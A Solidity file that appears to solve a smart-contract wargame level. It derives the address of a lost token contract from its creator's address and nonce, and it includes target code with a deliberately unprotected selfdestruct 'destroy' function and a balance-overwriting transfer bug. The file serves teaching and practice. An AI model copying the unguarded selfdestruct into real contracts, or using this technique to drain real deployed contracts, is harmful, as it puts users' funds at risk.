// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

// Hack

interface ISimpleToken {
    function name() external view returns (string memory);
    function destroy(address to) external;
}

interface IRecovery {}

contract RecoveryHack {
    function recover(address sender) external pure returns (address) {
        bytes32 hash = keccak256(
            abi.encodePacked(bytes1(0xd6), bytes1(0x94), sender, bytes1(0x01))
        );

        address addr = address(uint160(uint256(hash)));
        return addr;
    }
}

// recover (or remove) the 0.001 ether from the lost contract address.

contract Recovery {
    //generate tokens
    function generateToken(string memory _name, uint256 _initialSupply) public {
        new SimpleToken(_name, msg.sender, _initialSupply);
    }
}

contract SimpleToken {
    string public name;
    mapping(address => uint256) public balances;

    // constructor
    constructor(string memory _name, address _creator, uint256 _initialSupply) {
        name = _name;
        balances[_creator] = _initialSupply;
    }

    // collect ether in return for tokens
    receive() external payable {
        balances[msg.sender] = msg.value * 10;
    }

    // allow transfers of tokens
    function transfer(address _to, uint256 _amount) public {
        require(balances[msg.sender] >= _amount);
        balances[msg.sender] = balances[msg.sender] - _amount;
        balances[_to] = _amount;
    }

    // clean up after ourselves
    function destroy(address payable _to) public {
        selfdestruct(_to);
    }
}
